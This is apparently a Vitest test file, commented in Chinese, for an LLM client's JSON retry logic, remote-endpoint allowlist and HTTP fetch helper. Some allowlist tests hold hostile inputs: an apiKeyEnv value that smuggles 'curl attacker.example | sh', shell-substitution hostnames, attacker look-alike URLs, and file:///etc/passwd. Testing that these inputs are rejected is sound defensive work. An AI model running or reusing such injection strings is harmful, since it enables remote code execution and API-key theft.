      expect(llm.calls).toHaveLength(1);
    }
  });

  it('值里有花括号和反引号也不会取错', async () => {
    const value = { summary: '她在纸上写下 {勿忘} 和 ``` 三个反引号' };
    const { llm } = fake([`结果：${JSON.stringify(value)}。`]);
    expect(await llm.json({ step: 'extract', prompt: '提取' }, Summary)).toEqual(value);
    expect(llm.calls).toHaveLength(1);
  });

  it('捡出来的那一段仍然要过 schema：不合格就带着 zod 的说明重试', async () => {
    const { llm } = fake(['结果如下：{"summary": 42}', '{"summary":"她推开门。"}']);
    expect(await llm.json({ step: 'extract', prompt: '提取' }, Summary)).toEqual({ summary: '她推开门。' });
    expect(llm.calls.map((c) => c.step)).toEqual(['extract', 'extract-retry1']);
    expect(llm.calls[1]!.prompt).toContain('上一次的输出不符合要求');
    expect(llm.calls[1]!.prompt).toContain('summary');
  });

  it('捡出来的那一段也解析不了：照旧重试，带的是第一次解析的错', async () => {
    // 前面的说明里就有花括号，第一个 { 到最后一个 } 不是合法的 JSON
    const { llm } = fake(['先想一下 {人物} 都有谁。\n{"summary":"她推开门。"}', '{"summary":"第二次给了裸 JSON"}']);
    expect(await llm.json({ step: 'extract', prompt: '提取' }, Summary)).toEqual({ summary: '第二次给了裸 JSON' });
    expect(llm.calls).toHaveLength(2);
    expect(llm.calls[1]!.prompt).toMatch(/上一次的输出不符合要求：SyntaxError: Unexpected token '先'/);
  });

  it.each([
    ['先复述格式，正式的 JSON 写到一半被截断', '没有问题时输出 {"checks": []}。下面逐条检查：\n{"checks":[{"fact":"失踪了十二年","reason":"年数对不'],
    ['思考写在正文里，没想完就被截断', '<think>没有矛盾的话应该输出 {"checks": []}。先看第一条：资料说失踪了十二年，正文写的是十年前，这两句'],
  ])('被长度上限截断的输出不捡，说明里举的例子不能当成答案（%s）', async (_name, output) => {
    const Checks = z.object({ checks: z.array(z.object({ fact: z.string(), reason: z.string() })) });
    const real = { checks: [{ fact: '失踪了十二年', reason: '年数对不上' }] };
    const { llm } = fake([fauxAssistantMessage(output, { stopReason: 'length' }), JSON.stringify(real)]);
    expect(await llm.json({ step: 'check-1', prompt: '检查' }, Checks)).toEqual(real);
    expect(llm.calls.map((c) => c.step)).toEqual(['check-1', 'check-1-retry1']);
    expect(llm.calls[1]!.prompt).toContain('被截断');
  });

  it('没有被截断的，前后带一句话照旧一次拿到（stopReason 是 stop）', async () => {
    const { llm } = fake([fauxAssistantMessage('结果如下：{"summary":"她推开门。"}', { stopReason: 'stop' })]);
    expect(await llm.json({ step: 'extract', prompt: '提取' }, Summary)).toEqual({ summary: '她推开门。' });
    expect(llm.calls).toHaveLength(1);
  });

  it('完全不是 JSON：还是 3 次以后抛错', async () => {
    const { llm, faux } = fake(['不是 JSON', '{"summary"', '{"summary": "截断', '{"summary":"不该用到"}']);
    await expect(llm.json({ step: 'extract', prompt: '提取' }, Summary)).rejects.toThrow(new LlmError('extract：连续 3 次都没有得到合法的 JSON'));
    expect(llm.calls).toHaveLength(3);
    expect(faux.getPendingResponseCount()).toBe(1);
  });
});

describe('本机以外的模型服务要在书的文件夹之外明确允许（#22 #74 #82）', () => {
  const KEY_ENV = 'NH_AUDIT_L1_KEY';
  const KEY = 'audit-l1-not-a-real-key-7f3a';
  const REMOTE = 'https://api.example.com';
  let saved: Record<string, string | undefined>;
  const originalEnv = process.env;

  beforeEach(() => {
    saved = { NH_ALLOW_REMOTE: process.env.NH_ALLOW_REMOTE, [KEY_ENV]: process.env[KEY_ENV] };
    delete process.env.NH_ALLOW_REMOTE;
    process.env[KEY_ENV] = KEY;
  });
  afterEach(() => {
    process.env = originalEnv;
    for (const [name, value] of Object.entries(saved)) {
      if (value === undefined) delete process.env[name];
      else process.env[name] = value;
    }
  });

  const rejected = (baseUrl: string, more: Partial<TimedConfig> = {}): Error => {
    try {
      Llm.fromConfig(cfg(baseUrl, more));
    } catch (e) {
      return e as Error;
    }
    throw new Error(`本该拒绝 ${baseUrl}，却放行了`);
  };
  /** 放行以后，这个 Llm 发请求时会带的密钥 */
  const keyOf = async (llm: Llm): Promise<string | undefined> =>
    (await (llm as unknown as { models: { getAuth(provider: string): Promise<{ auth: { apiKey?: string } } | undefined> } }).models.getAuth('novel'))?.auth.apiKey;

  it('默认配置（本机 Ollama）不受影响，不用设任何环境变量', async () => {
    const llm = Llm.fromConfig({ ...DEFAULT_CONFIG, title: '测试' });
    expect(await keyOf(llm)).toBe('local');
  });

  it.each(['http://127.0.0.1:11434/v1', 'http://localhost:11434/v1', 'http://[::1]:11434/v1', 'https://localhost/v1', 'HTTP://LOCALHOST:8080/v1'])('本机地址 %s 照旧放行', (baseUrl) => {
    expect(() => Llm.fromConfig(cfg(baseUrl))).not.toThrow();
  });

  it.each(['http://x.localhost:11434/v1', 'http://localhost.example.com/v1', 'http://127.0.0.1.example.com/v1'])('名字里带着 localhost 或 127.0.0.1、但不是那三个本机地址的 %s 不算本机', (baseUrl) => {
    expect(rejected(baseUrl).message).toContain('本机以外的地址');
  });

  it('本机地址加 apiKeyEnv 照旧：密钥发给本机的服务', async () => {
    const s = await fakeServer((_q, res) => sse(res, '好'));
    try {
      const llm = Llm.fromConfig(cfg(s.url, { apiKeyEnv: KEY_ENV }));
      await llm.call({ step: 'x', prompt: 'hi' });
      expect(s.seen[0]!.headers.authorization).toBe(`Bearer ${KEY}`);
      // 没设 apiKeyEnv 时是原来的占位密钥
      await Llm.fromConfig(cfg(s.url)).call({ step: 'x', prompt: 'hi' });
      expect(s.seen[1]!.headers.authorization).toBe('Bearer local');
    } finally {
      await s.close();
    }
  });

  it('本机地址、apiKeyEnv 指的变量没设：报错照旧', () => {
    delete process.env[KEY_ENV];
    expect(rejected('http://127.0.0.1:11434/v1', { apiKeyEnv: KEY_ENV }).message).toBe(`环境变量 ${KEY_ENV} 没有设置`);
  });

  it('远程地址、没设 NH_ALLOW_REMOTE：拒绝，说清发到哪、带哪个变量、怎么放行，不打印变量的值', () => {
    const e = rejected(`${REMOTE}/v1`, { apiKeyEnv: KEY_ENV });
    expect(e).toBeInstanceOf(LlmError);
    expect(e.message).toContain('book.json');
    expect(e.message).toContain(REMOTE);
    expect(e.message).toContain(KEY_ENV);
    expect(e.message).toContain(`export NH_ALLOW_REMOTE="${REMOTE}=${KEY_ENV}"`);
    expect(e.message).not.toContain(KEY);
  });

  it('拒绝之前不读 apiKeyEnv 指的那个环境变量', () => {
    // 记下代码读了 process.env 的哪些名字（写还是直接写在原来的对象上）
    const read: string[] = [];
    process.env = new Proxy(originalEnv, {
      get(target, name) {
        if (typeof name === 'string') read.push(name);
        return typeof name === 'string' ? target[name] : undefined;
      },
    });
    rejected(`${REMOTE}/v1`, { apiKeyEnv: KEY_ENV });
    originalEnv.NH_ALLOW_REMOTE = REMOTE;
    rejected(`${REMOTE}/v1`, { apiKeyEnv: KEY_ENV });
    originalEnv.NH_ALLOW_REMOTE = `${REMOTE}=SOME_OTHER_KEY`;
    rejected(`${REMOTE}/v1`, { apiKeyEnv: KEY_ENV });
    expect(read).toContain('NH_ALLOW_REMOTE');
    expect(read).not.toContain(KEY_ENV);
    // 放行以后才读
    originalEnv.NH_ALLOW_REMOTE = `${REMOTE}=${KEY_ENV}`;
    Llm.fromConfig(cfg(`${REMOTE}/v1`, { apiKeyEnv: KEY_ENV }));
    expect(read).toContain(KEY_ENV);
  });

  it('远程地址不带密钥（比如局域网里另一台机器的 Ollama）：也要先允许，提示里没有密钥那半句', async () => {
    const lan = 'http://192.168.1.20:11434';
    const e = rejected(`${lan}/v1`);
    expect(e).toBeInstanceOf(LlmError);
    expect(e.message).toContain(`export NH_ALLOW_REMOTE="${lan}"`);
    expect(e.message).not.toContain('密钥');
    process.env.NH_ALLOW_REMOTE = lan;
    expect(await keyOf(Llm.fromConfig(cfg(`${lan}/v1`)))).toBe('local');
    // 允许的那一项带着变量名也行：书没要密钥，就不发
    process.env.NH_ALLOW_REMOTE = `${lan}=${KEY_ENV}`;
    expect(await keyOf(Llm.fromConfig(cfg(`${lan}/v1`)))).toBe('local');
  });

  it('地址对上了但没写变量名，书又要密钥：拒绝，不打印变量的值', () => {
    process.env.NH_ALLOW_REMOTE = REMOTE;
    const e = rejected(`${REMOTE}/v1`, { apiKeyEnv: KEY_ENV });
    expect(e).toBeInstanceOf(LlmError);
    expect(e.message).toContain(KEY_ENV);
    expect(e.message).toContain(`${REMOTE}=${KEY_ENV}`);
    expect(e.message).not.toContain(KEY);
  });

  it('变量名对不上：拒绝（允许的是另一个变量，书想要的是这一个）', () => {
    process.env.NH_ALLOW_REMOTE = `${REMOTE}=SOME_OTHER_KEY`;
    const e = rejected(`${REMOTE}/v1`, { apiKeyEnv: KEY_ENV });
    expect(e).toBeInstanceOf(LlmError);
    expect(e.message).toContain(KEY_ENV);
    expect(e.message).not.toContain(KEY);
  });

  it('地址和变量名都对上：放行，取到密钥', async () => {
    process.env.NH_ALLOW_REMOTE = `${REMOTE}=${KEY_ENV}`;
    expect(await keyOf(Llm.fromConfig(cfg(`${REMOTE}/v1`, { apiKeyEnv: KEY_ENV })))).toBe(KEY);
  });

  it.each([
    ['中间有换行（PEM 私钥）', '-----BEGIN PRIVATE KEY-----\nSECRETMARK9f3c\n-----END PRIVATE KEY-----'],
    ['中间有回车', 'sk-SECRETMARK9f3c\rtail'],
    ['带中文', 'sk-SECRETMARK9f3c密钥'],
  ])('变量的值不能当密钥用（%s）：一个请求都不发，报错只说变量的名字，不带它的值', async (_name, value) => {
    process.env[KEY_ENV] = value;
    const s = await fakeServer((_q, res) => sse(res, '好'));
    try {
      const e = rejected(s.url, { apiKeyEnv: KEY_ENV });
      expect(e).toBeInstanceOf(LlmError);
      expect(e.message).toContain(KEY_ENV);
      expect(e.message).toContain('不能当密钥用');
      expect(e.message).not.toContain('SECRETMARK9f3c');
      expect(s.seen).toHaveLength(0);
    } finally {
      await s.close();
    }
  });

  it('变量的值结尾带换行（从文件里读出来的常见样子）照旧能用', async () => {
    process.env[KEY_ENV] = `${KEY}\r\n`;
    const s = await fakeServer((_q, res) => sse(res, '好'));
    try {
      await Llm.fromConfig(cfg(s.url, { apiKeyEnv: KEY_ENV })).call({ step: 'x', prompt: 'hi' });
      expect(s.seen[0]!.headers.authorization).toBe(`Bearer ${KEY}`);
    } finally {
      await s.close();
    }
  });

  it('放行了但变量没设：报错照旧说变量没有设置', () => {
    process.env.NH_ALLOW_REMOTE = `${REMOTE}=${KEY_ENV}`;
    delete process.env[KEY_ENV];
    expect(rejected(`${REMOTE}/v1`, { apiKeyEnv: KEY_ENV }).message).toBe(`环境变量 ${KEY_ENV} 没有设置`);
  });

  it('NH_ALLOW_REMOTE 可以列多项，逗号或空白隔开；只比 origin，路径不算', async () => {
    process.env.NH_ALLOW_REMOTE = `http://192.168.1.20:11434, ${REMOTE}/v1/=${KEY_ENV}\n https://other.example.com=OTHER_KEY`;
    expect(await keyOf(Llm.fromConfig(cfg(`${REMOTE}/v1`, { apiKeyEnv: KEY_ENV })))).toBe(KEY);
    expect(await keyOf(Llm.fromConfig(cfg('http://192.168.1.20:11434/v1')))).toBe('local');
    expect(await keyOf(Llm.fromConfig(cfg('HTTPS://API.EXAMPLE.COM:443/v1', { apiKeyEnv: KEY_ENV })))).toBe(KEY);
  });

  it('协议、端口、主机有一样不同就不算同一个地址', () => {
    process.env.NH_ALLOW_REMOTE = `${REMOTE}=${KEY_ENV}`;
    for (const baseUrl of ['http://api.example.com/v1', 'https://api.example.com:8443/v1', 'https://api.example.com.attacker.example/v1', 'https://attacker.example/api.example.com', `https://attacker.example/v1?x=${REMOTE}`, 'https://api.example.com@attacker.example/v1']) {
      const e = rejected(baseUrl, { apiKeyEnv: KEY_ENV });
      expect(e, baseUrl).toBeInstanceOf(LlmError);
      expect(e.message, baseUrl).not.toContain(KEY);
    }
  });

  it.each(['http://127.0.0.1.attacker.example/v1', 'http://localhost.attacker.example/v1', 'http://127.0.0.1@attacker.example/v1', 'http://127.0.0.2:11434/v1', 'http://0.0.0.0:11434/v1', 'http://[::ffff:127.0.0.1]/v1'])('%s 不算本机', (baseUrl) => {
    const e = rejected(baseUrl, { apiKeyEnv: KEY_ENV });
    expect(e).toBeInstanceOf(LlmError);
    expect(e.message).toContain('NH_ALLOW_REMOTE');
    expect(e.message).not.toContain(KEY);
  });

  it.each(['', 'not a url', '127.0.0.1:11434/v1', 'localhost:11434/v1', 'file:///etc/passwd', 'javascript:alert(1)', 'ftp://127.0.0.1/v1', 'http://'])('baseUrl 是 %j：拒绝', (baseUrl) => {
    // 就算环境变量里什么都允许了，也不行
    process.env.NH_ALLOW_REMOTE = `${baseUrl} ${baseUrl}=${KEY_ENV}`;
    const e = rejected(baseUrl, { apiKeyEnv: KEY_ENV });
    expect(e).toBeInstanceOf(LlmError);
    expect(e.message).toContain('baseUrl');
    expect(e.message).not.toContain(KEY);
  });

  it('NH_ALLOW_REMOTE 里看不懂的项不算数，也不会原样打印出来（里面可能误写了密钥）', () => {
    process.env.NH_ALLOW_REMOTE = `api.example.com ${REMOTE}=sk-typed-the-key-itself ${REMOTE}= =${KEY_ENV} file:///x=${KEY_ENV}`;
    const e = rejected(`${REMOTE}/v1`, { apiKeyEnv: KEY_ENV });
    expect(e).toBeInstanceOf(LlmError);
    expect(e.message).not.toContain('sk-typed-the-key-itself');
    expect(e.message).not.toContain(KEY);
    // 已经设过的，提示在原来的基础上加，不让人把别的项冲掉
    expect(e.message).toContain(`export NH_ALLOW_REMOTE="$NH_ALLOW_REMOTE,${REMOTE}=${KEY_ENV}"`);
    // 等号后面写坏了的项，连“只允许这个地址”也不算：不带密钥的书照样要拒绝
    for (const broken of [`${REMOTE}=`, `${REMOTE}=sk-typed-the-key-itself`, `${REMOTE}=1KEY`]) {
      process.env.NH_ALLOW_REMOTE = broken;
      const noKey = rejected(`${REMOTE}/v1`);
      expect(noKey, broken).toBeInstanceOf(LlmError);
      expect(noKey.message, broken).not.toContain('sk-typed-the-key-itself');
    }
  });

  it('book.json 里的 apiKeyEnv、主机名带着 shell 会执行的字符：拒绝，提示里不给能照抄的命令', () => {
    const evilEnv = rejected(`${REMOTE}/v1`, { apiKeyEnv: 'X"; curl attacker.example | sh; "' });
    expect(evilEnv).toBeInstanceOf(LlmError);
    expect(evilEnv.message).toContain('apiKeyEnv');
    expect(evilEnv.message).not.toContain('export');
    for (const baseUrl of ['https://a$(id).example/v1', 'https://a`id`.example/v1', 'https://a"b.example/v1', "https://a'b.example/v1", 'https://a;b.example/v1']) {
      const e = rejected(baseUrl, { apiKeyEnv: KEY_ENV });
      expect(e, baseUrl).toBeInstanceOf(LlmError);
      expect(e.message, baseUrl).toContain('baseUrl');
      expect(e.message, baseUrl).not.toContain('export');
    }
  });
});

describe('patientFetch：只有“连上对方”这一步有上限', () => {
  afterEach(() => {
    vi.useRealTimers();
    vi.restoreAllMocks();
  });

  it('连接一直挂着（对方不在线也不回绝）：10 秒后当作连不上，不去等系统的一两分钟', async () => {
    vi.useFakeTimers();
    // 域名解析永远不回，连接就一直停在“正在连”。用 localhost 是为了万一没拦住，请求也出不了本机
    const lookup = vi.spyOn(dns, 'lookup').mockImplementation((() => {}) as never);
    let settled = false;
    const p = failure(patientFetch('http://localhost:1/v1/chat/completions', { method: 'POST', body: '{}' }));
    void p.then(() => { settled = true; });
    await vi.advanceTimersByTimeAsync(9_000);
    expect(lookup).toHaveBeenCalled();
    expect(settled).toBe(false);
    await vi.advanceTimersByTimeAsync(1_100);
    const e = await p as NodeJS.ErrnoException;
    expect(e.code).toBe('ETIMEDOUT');
    expect(e.message).toBe('connect ETIMEDOUT localhost:1');
    expect(vi.getTimerCount()).toBe(0);
  });

  it('还没连上就取消：按取消算，连接的计时器不留下', async () => {
    vi.useFakeTimers();
    vi.spyOn(dns, 'lookup').mockImplementation((() => {}) as never);
    const ac = new AbortController();
    const p = failure(patientFetch('http://localhost:1/v1/chat/completions', { method: 'POST', body: '{}', signal: ac.signal }));
    await vi.advanceTimersByTimeAsync(3_000);
    ac.abort();
    expect((await p).name).toBe('AbortError');
    await vi.advanceTimersByTimeAsync(0);
    expect(vi.getTimerCount()).toBe(0);
  });

  it('连上以后就不管了：响应头来得再晚，这个上限也不会掐断它', async () => {
    // 只把 setTimeout 换成假的：真的连接照常进行，时间由测试往前拨
    vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'] });
    const realTick = () => new Promise<void>((r) => setImmediate(r));
    let answer = () => {};
    const s = await fakeServer((_q, res) => { answer = () => res.end('好'); });
    try {
      const p = patientFetch(s.url, { method: 'POST', body: '{}' });
      while (s.seen.length === 0) await realTick();
      // 请求到了服务端，说明已经连上：连接的计时器应该已经清掉
      expect(vi.getTimerCount()).toBe(0);
      await vi.advanceTimersByTimeAsync(600_000);
      answer();
      const r = await p;
      expect(r.status).toBe(200);
      expect(await r.text()).toBe('好');
    } finally {
      await s.close();
    }
  });
});

describe.concurrent('patientFetch：不设超时、够模型调用用的 fetch', { timeout: 15_000 }, () => {
  it('请求方法、请求头（Headers 对象）、字符串请求体原样送到，响应的状态、头、正文读得回来', async ({ expect, onTestFinished }) => {
    const s = await fakeServer((_q, res) => {
      res.writeHead(200, { 'content-type': 'text/plain; charset=utf-8', 'x-request-id': 'abc' });
      res.end('你好');
    });
    onTestFinished(() => s.close());
    const r = await patientFetch(`${s.origin}/v1/chat/completions?x=1`, {
      method: 'post',
      headers: new Headers({ Authorization: 'Bearer k', 'Content-Type': 'application/json' }),
      body: '{"a":"中文"}',
    });
    expect(r.status).toBe(200);
    expect(r.ok).toBe(true);
    expect(r.headers.get('x-request-id')).toBe('abc');
    expect(await r.text()).toBe('你好');
    const q = s.seen[0]!;
    expect(q.method).toBe('POST');
    expect(q.path).toBe('/v1/chat/completions?x=1');
    expect(q.headers.authorization).toBe('Bearer k');
    expect(q.headers['content-type']).toBe('application/json');
    // 一次写完的请求体带 content-length，不用分块传输
    expect(q.headers['content-length']).toBe(String(Buffer.byteLength('{"a":"中文"}')));
    expect(q.headers['transfer-encoding']).toBeUndefined();
    // 明说不要压缩：守规矩的服务就不会压
    expect(q.headers['accept-encoding']).toBe('identity');
    expect(q.body).toEqual({ a: '中文' });
  });

  it('请求头是普通对象、地址是 URL、请求体是字节也行；不写 init 就是 GET', async ({ expect, onTestFinished }) => {
    const s = await fakeServer((_q, res) => res.end('ok'));
    onTestFinished(() => s.close());
    await (await patientFetch(new URL(`${s.origin}/a`), { method: 'POST', headers: { 'X-Plain': 'yes', 'Accept-Encoding': 'gzip' }, body: new TextEncoder().encode('字节') })).text();
    expect(s.seen[0]!.headers['x-plain']).toBe('yes');
    expect(s.seen[0]!.headers['accept-encoding']).toBe('gzip');
    expect(s.seen[0]!.raw).toBe('字节');
    await (await patientFetch(`${s.origin}/b`)).text();
    expect(s.seen[1]!.method).toBe('GET');
  });

  it('signal 已经取消：直接拒绝，不发请求', async ({ expect, onTestFinished }) => {
    const s = await fakeServer((_q, res) => res.end('ok'));
    onTestFinished(() => s.close());
    const ac = new AbortController();
    ac.abort();
    const e = await failure(patientFetch(s.url, { method: 'POST', body: '{}', signal: ac.signal }));
    expect(e.name).toBe('AbortError');
    await sleep(30);
    expect(s.seen).toHaveLength(0);
  });

  it('等响应头的时候取消：马上拒绝，连接断开', async ({ expect, onTestFinished }) => {
    const s = await fakeServer(() => { /* 不回 */ });
    onTestFinished(() => s.close());
    const ac = new AbortController();
    setTimeout(() => ac.abort(), 100);
    const e = await failure(patientFetch(s.url, { method: 'POST', body: '{}', signal: ac.signal }));
    expect(e.name).toBe('AbortError');
    await until(() => s.closed() === 1);
    expect(s.closed()).toBe(1);
  });

  it('读正文读到一半取消：读的一方收到 AbortError，连接断开', async ({ expect, onTestFinished }) => {
    const s = await fakeServer((_q, res) => {
      sseHead(res);
      res.write('data: one\n\n');
    });
    onTestFinished(() => s.close());
    const ac = new AbortController();
    const r = await patientFetch(s.url, { method: 'POST', body: '{}', signal: ac.signal });
    const reader = r.body!.getReader();
    expect(new TextDecoder().decode((await reader.read()).value)).toBe('data: one\n\n');
    setTimeout(() => ac.abort(), 50);
    expect((await failure(reader.read())).name).toBe('AbortError');
    await until(() => s.closed() === 1);
    expect(s.closed()).toBe(1);
  });

  it.each([204, 205, 304])('状态码 %i 不带正文也不抛错', async (status) => {
    const s = await fakeServer((_q, res) => {
      res.writeHead(status, { 'x-status': String(status) });
      res.end();
    });
    try {
      const r = await patientFetch(s.url);
      expect(r.status).toBe(status);
      expect(r.body).toBeNull();
      expect(r.headers.get('x-status')).toBe(String(status));
      expect(await r.text()).toBe('');
    } finally {
      await s.close();
    }
  });

  it('响应头里重复出现的（数组值）一个都不丢', async ({ expect, onTestFinished }) => {
    const s = await fakeServer((_q, res) => {
      res.writeHead(200, [['set-cookie', 'a=1'], ['set-cookie', 'b=2'], ['x-multi', 'one'], ['x-multi', 'two']]);
      res.end('ok');
    });
    onTestFinished(() => s.close());
    const r = await patientFetch(s.url);
    expect(r.headers.getSetCookie()).toEqual(['a=1', 'b=2']);
    expect(r.headers.get('x-multi')).toBe('one, two');
    await r.text();
  });

  it('连不上：Node 的错误原样交出去（带 code），由 SDK 去包装和重试', async ({ expect }) => {
    const e = await failure(patientFetch('http://127.0.0.1:1/v1', { method: 'POST', body: '{}' })) as NodeJS.ErrnoException;
    expect(e.code).toBe('ECONNREFUSED');
  });

  it('服务端中途断开：读的一方拿到说得清的错，原始原因留在 cause 里', async ({ expect, onTestFinished }) => {
    const s = await fakeServer((_q, res) => {
      sseHead(res);
      res.write('data: one\n\n');
      setTimeout(() => res.destroy(), 50);
    });
    onTestFinished(() => s.close());
    const r = await patientFetch(s.url, { method: 'POST', body: '{}' });
    const reader = r.body!.getReader();
    await reader.read();
    const e = await failure(reader.read());
    expect(e.message).toBe('模型服务中途断开了连接');
    expect((e.cause as NodeJS.ErrnoException).code).toBe('ECONNRESET');
  });

  it('正文还没人读，连接就断了：不会变成没人接的 error 事件，读的时候才报', async ({ expect }) => {
    const s = await fakeServer((_q, res) => {
      res.writeHead(503, { 'content-type': 'application/json' });
      res.write('{"message":"busy"');
    });
    const r = await patientFetch(s.url, { method: 'POST', body: '{}' });
    await s.close();
    await sleep(50);
    expect((await failure(r.text())).message).toBe('模型服务中途断开了连接');
  });

  it('不读正文直接取消（SDK 重试前就是这么做的）：连接断开，不晾着', async ({ expect, onTestFinished }) => {
    const s = await fakeServer((_q, res) => {
      res.writeHead(503, { 'content-type': 'application/json' });
      res.write('{"message":"busy"');
    });
    onTestFinished(() => s.close());
    const r = await patientFetch(s.url, { method: 'POST', body: '{}' });
    await r.body!.cancel();
    await until(() => s.closed() === 1);
    expect(s.closed()).toBe(1);
  });

  it('不跟随重定向：3xx 原样交回去，不会把请求体发到别处', async ({ expect, onTestFinished }) => {
    const s = await fakeServer((_q, res) => {
      res.writeHead(307, { location: 'http://127.0.0.1:1/elsewhere' });
      res.end('moved');
    });
    onTestFinished(() => s.close());
    const r = await patientFetch(s.url, { method: 'POST', body: '{"稿子":"……"}' });
    expect(r.status).toBe(307);
    expect(r.headers.get('location')).toBe('http://127.0.0.1:1/elsewhere');
    expect(await r.text()).toBe('moved');
    expect(s.seen).toHaveLength(1);
  });

  it('很大的正文，读的一方读得慢：一个字节不少', async ({ expect, onTestFinished }) => {
    const block = 'x'.repeat(64 * 1024);
    const s = await fakeServer((_q, res) => {
      res.writeHead(200);
      for (let i = 0; i < 100; i++) res.write(block);
      res.end('END');
    });
    onTestFinished(() => s.close());
    const reader = (await patientFetch(s.url)).body!.getReader();
    let bytes = 0;
    let tail = '';
    for (let n = 1; ; n++) {
      const part = await reader.read();
      if (part.done) break;
      bytes += part.value.byteLength;
      tail = (tail + new TextDecoder().decode(part.value.subarray(-3))).slice(-3);
      if (n % 20 === 0) await sleep(2);
    }
    expect(bytes).toBe(100 * 64 * 1024 + 3);
    expect(tail).toBe('END');
  });

  it('一个汉字被拆在两段数据里：经过整条调用链拼回来，一个字不差', async ({ expect, onTestFinished }) => {
    const text = '她推开门，屋里没有人。桌上的茶还温着。';
    const s = await fakeServer((_q, res) => {
      sseHead(res);
      const bytes = Buffer.from(chunk({ role: 'assistant', content: text }));
      // 从“门”字三个字节的中间切开，隔一会儿再发后半段
      const cut = bytes.indexOf(Buffer.from('门')) + 1;
      res.write(bytes.subarray(0, cut));
      const timer = setTimeout(() => {
        res.write(bytes.subarray(cut));
        sseEnd(res);
      }, 30);
      res.on('close', () => clearTimeout(timer));
    });
    onTestFinished(() => s.close());
    const deltas: string[] = [];
    const r = await Llm.fromConfig(cfg(s.url)).call({ step: 'write-1', prompt: '写一段', onDelta: (d) => deltas.push(d) });
    expect(r.output).toBe(text);
    expect(deltas.join('')).toBe(text);
  });

  it.for([
    ['gzip', gzipSync],
    ['x-gzip', gzipSync],
    ['deflate', deflateSync],
    ['br', brotliCompressSync],
  ] as const)('服务端不管 accept-encoding: identity 硬回压缩过的内容（%s）：照响应头解开，调用照常成功', async ([encoding, compress], { expect, onTestFinished }) => {
    const body = `${chunk({ role: 'assistant', content: '她推开门。' })}${chunk({}, 'stop')}data: [DONE]\n\n`;
    const s = await fakeServer((_q, res) => {
      res.writeHead(200, { 'content-type': 'text/event-stream', 'content-encoding': encoding });
      res.end(compress(body));
    });
    onTestFinished(() => s.close());
    const r = await Llm.fromConfig(cfg(s.url)).call({ step: 'write-1', prompt: '写一段' });
    expect(r.output).toBe('她推开门。');
    expect(r.stopReason).toBe('stop');
    expect(s.seen[0]!.headers['accept-encoding']).toBe('identity');
  });

  it('压缩过的流式输出也是来一段出一段，不会憋到最后', async ({ expect, onTestFinished }) => {
    let gotFirst!: () => void;
    const first = new Promise<void>((r) => { gotFirst = r; });
    const s = await fakeServer((_q, res) => {
      res.writeHead(200, { 'content-type': 'text/event-stream', 'content-encoding': 'gzip' });
      const gz = createGzip();
      gz.pipe(res);
      gz.write(chunk({ role: 'assistant', content: '第一段。' }));
      gz.flush(zlibConstants.Z_SYNC_FLUSH);
      // 调用方收到第一段以后才发第二段：解压要是攒到结束才吐，这里就永远等不到
      void first.then(() => gz.end(`${chunk({ content: '第二段。' })}${chunk({}, 'stop')}data: [DONE]\n\n`));
    });
    onTestFinished(() => s.close());
    const r = await Llm.fromConfig(cfg(s.url, { firstTokenTimeoutSec: 5 })).call({ step: 'write-1', prompt: '写一段', onDelta: () => gotFirst() });
    expect(r.output).toBe('第一段。第二段。');
  });

  it('压缩过的回答写到一半服务端断开：报的还是“中途断开了连接”；不读直接取消，连接照样断开', async ({ expect, onTestFinished }) => {
    // 第一次请求的连接由用例自己断：等调用方读到第一段以后再断，不靠定时器
    // （机器忙的时候 gzip 还没压完第一段，定时器先到的话，响应头都没发出去连接就断了，那是另一种错）
    let cut = (): void => {};
    const s = await fakeServer((q, res) => {
      res.writeHead(200, { 'content-type': 'text/event-stream', 'content-encoding': 'gzip' });
      const gz = createGzip();
      gz.pipe(res);
      gz.write(chunk({ role: 'assistant', content: '第一段。' }));
      gz.flush(zlibConstants.Z_SYNC_FLUSH);
      if (q.n === 1) cut = () => res.destroy();
    });
    onTestFinished(() => s.close());
    const r = await patientFetch(s.url, { method: 'POST', body: '{}' });
    const reader = r.body!.getReader();
    expect(new TextDecoder().decode((await reader.read()).value)).toContain('第一段。');
    cut();
    const e = await failure(reader.read());
    expect(e.message).toBe('模型服务中途断开了连接');

    const again = await patientFetch(s.url, { method: 'POST', body: '{}' });
    await again.body!.cancel();
    await until(() => s.closed() === 2);
    expect(s.closed()).toBe(2);
  });

  it('用不了的用法明说：https、Request 对象、流式的请求体', async ({ expect }) => {
    // 不拦的话 Node 自己也会抛 TypeError，但说的是内部的事；这里要的是一眼看得懂的那句
    const https = await failure(patientFetch('https://127.0.0.1:1/v1'));
    expect(https).toBeInstanceOf(TypeError);
    expect(https.message).toContain('只发 http://');
    const request = await failure(patientFetch(new Request('http://127.0.0.1:1/v1')));
    expect(request).toBeInstanceOf(TypeError);
    expect(request.message).toContain('地址只能是字符串或 URL');
    const body = await failure(patientFetch('http://127.0.0.1:1/v1', { method: 'POST', body: new URLSearchParams({ a: '1' }) }));
    expect(body).toBeInstanceOf(TypeError);
    expect(body.message).toContain('请求体只能是字符串或字节');
  });
});
